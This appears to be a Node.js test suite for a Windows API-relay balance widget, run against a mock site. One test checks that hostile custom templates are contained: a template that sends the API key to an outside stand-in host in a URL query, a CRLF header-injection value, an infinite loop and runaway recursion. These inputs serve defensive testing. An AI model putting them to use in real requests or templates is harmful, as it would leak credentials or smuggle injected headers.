// node --test tests/relay.test.js   需先构建；EXE 环境变量可指定 exe 路径。
// 在临时目录里运行 exe 副本，只启用模拟站点，不读取任何真实账号。
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs'), os = require('node:os'), path = require('node:path');
const { execFile } = require('node:child_process');
const mock = require('./mock-site');
const EXE = path.resolve(process.env.EXE || path.join(__dirname, '../UsageWidget.exe'));
let srv;
test.before(async () => { srv = await mock.start(); });
test.after(() => srv.close());

const OFF = ['Codex', 'Antigravity', 'Muse', 'DeepSeek', 'Claude'].map((s) => `[${s}]\r\nEnabled=0\r\n`).join('');
function setup(sites) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'uw-'));
  fs.copyFileSync(EXE, path.join(dir, 'UsageWidget.exe'));
  fs.mkdirSync(path.join(dir, 'sites'));
  let ini = `[General]\r\nLanguage=zh\r\nBgOpacity=255\r\n${OFF}`;
  sites.forEach((s, i) => {
    const { code, ...rest } = { Name: `s${i + 1}`, ApiKey: mock.KEY, Template: 'usage', ...s };
    if (code) { rest.Template = 'custom'; fs.writeFileSync(path.join(dir, 'sites', `${i + 1}.js`), code); }
    ini += `[Site.${i + 1}]\r\n` + Object.entries(rest).map(([k, v]) => `${k}=${v}\r\n`).join('');
  });
  fs.writeFileSync(path.join(dir, 'UsageWidget.ini'), '\ufeff' + ini, 'utf16le');
  return dir;
}
const run = (dir, ...args) => new Promise((ok, no) => execFile(path.join(dir, 'UsageWidget.exe'), args, { timeout: 50000 }, (e) => (e ? no(e) : ok())));
async function dump(sites) {
  const dir = setup(sites), out = path.join(dir, 'out.txt');
  await run(dir, '--dump', out);
  const lines = fs.readFileSync(out, 'utf8').trim().split('\n').map((l) => l.split('\t'));
  const ini = fs.readFileSync(path.join(dir, 'UsageWidget.ini'), 'utf16le');
  fs.rmSync(dir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
  return { lines, ini };
}
// 在 JS 里自行处理 {{baseUrl}} 的写法
const USER = '({ request: { url: "{{baseUrl}}".replace(/\\/+$/, "").replace(/\\/v1$/, "") + "/v1/usage", method: "GET", headers: { "Authorization": "Bearer {{apiKey}}" } }, extractor: function(response) { return { remaining: response?.remaining, unit: response?.unit ?? "USD" }; } })';
const at = (scene) => `${srv.url}/${scene}`;

test.describe('relay', { concurrency: true }, () => {
test('两种内置模板', async () => {
  const { lines, ini } = await dump([
    { BaseUrl: at('ok') }, { BaseUrl: at('nested') }, { BaseUrl: at('balance') }, { BaseUrl: at('ok/v1/') },
    { BaseUrl: at('ok'), Template: 'quota' }, { BaseUrl: at('ok'), Template: 'quota', Divisor: 500000, Unit: 'CNY' },
    { BaseUrl: at('low'), LowBalance: 1, Name: '中文 & 站点' },
  ]);
  assert.deepEqual(lines, [
    ['s1', 'ok', '$12.34', '', ''], ['s2', 'ok', '¥8.50', '', ''], ['s3', 'ok', '$0.00', '', '余额不足'], ['s4', 'ok', '$12.34', '', ''],
    ['s5', 'ok', '$73.00', '已用 $14.60', 'vip'], ['s6', 'ok', '¥10.00', '已用 ¥2.00', 'vip'],
    ['中文 & 站点', 'ok', '$0.82', '', '余额不足'],
  ]);
  assert.ok(!ini.includes(mock.KEY) && /KeyEnc=[0-9a-f]{100,}/.test(ini), '明文 Key 应自动转为密文');
});
test('失败时显示原因，不泄露 Key', async () => {
  const { lines } = await dump([
    { BaseUrl: at('fail'), Template: 'quota' }, { BaseUrl: at('inactive') }, { BaseUrl: at('empty') }, { BaseUrl: at('html') },
    { BaseUrl: at('jump') }, { BaseUrl: at('big') }, { BaseUrl: at('ok'), ApiKey: 'sk-wrong' }, { BaseUrl: at('ok'), ApiKey: '' },
    { BaseUrl: 'ftp://x' }, { BaseUrl: 'http://127.0.0.1:1' }, { BaseUrl: at('x/y') },
  ]);
  const want = [/令牌已过期/, /已停用/, /没有余额/, /不是 JSON/, /跳转/, /过大/, /无效或无权限 \(401\)：bad key Bearer \*\*\*$/, /还没有填写/, /地址无效/, /无法连接/, /接口不存在.*404/];
  assert.equal(lines.length, want.length);
  want.forEach((re, i) => { assert.equal(lines[i][1], 'fail'); assert.match(lines[i][2], re); });
});
test('自定义模板：原样粘贴可用，隔离，不外发 Key，不卡死', async () => {
  const ext = 'extractor: (r) => ({ remaining: r.remaining })';
  const { lines } = await dump([
    { BaseUrl: at('ok'), code: `({ request: { url: "{{baseUrl}}/v1/usage", headers: { Authorization: "Bearer {{ apiKey }}" } }, ${ext} });\n` },
    { BaseUrl: at('ok'), code: `({ request: { url: "http://example.invalid/?k={{apiKey}}" }, ${ext} })` },
    { BaseUrl: at('ok'), code: '(() => { for (;;); })()' },
    { BaseUrl: at('ok'), code: '({ request: {' },
    { BaseUrl: at('ok'), code: `({ request: { url: "{{baseUrl}}/v1/usage", headers: { "X": "a\\r\\nB: c" } }, ${ext} })` },
    { BaseUrl: at('ok'), code: `({ request: { url: "{{baseUrl}}/v1/usage", headers: { Authorization: "Bearer {{apiKey}}" } }, extractor: () => { const f = () => f(); return f(); } })` },
    { BaseUrl: at('ok'), code: '({})' },
    { BaseUrl: at('ok'), code: USER + USER },
    { BaseUrl: at('ok/v1/'), code: USER },
  ]);
  assert.deepEqual(lines.pop().slice(1, 3), ['ok', '$12.34']);
  assert.deepEqual(lines[0].slice(1, 3), ['ok', '$12.34']);
  [/已拦截/, /执行超时/, /模板有误/, /模板有误/, /解析失败/, /模板有误/, /多个模板/].forEach((re, i) => assert.match(lines[i + 1][2], re));
});
test('服务器无响应时超时', async () => {
  const { lines } = await dump([{ BaseUrl: at('slow') }]);
  assert.match(lines[0][2], /超时/);
});
if (process.env.SHOTS) test('渲染截图', async () => {
  const dir = setup([
    { Name: '站点A', BaseUrl: at('ok') }, { Name: '名字比较长的中转站', BaseUrl: at('ok'), Template: 'quota', Divisor: 500000 },
    { Name: '站点C', BaseUrl: at('low'), LowBalance: 1 }, { Name: '站点D', BaseUrl: at('ok'), ApiKey: 'sk-wrong' },
  ]);
  fs.mkdirSync(process.env.SHOTS, { recursive: true });
  for (const [n, a] of [['expanded', []], ['compact', ['--compact']], ['light', ['--light', '--en']]]) await run(dir, '--render', path.join(path.resolve(process.env.SHOTS), n + '.bmp'), ...a);
  fs.rmSync(dir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
});
});
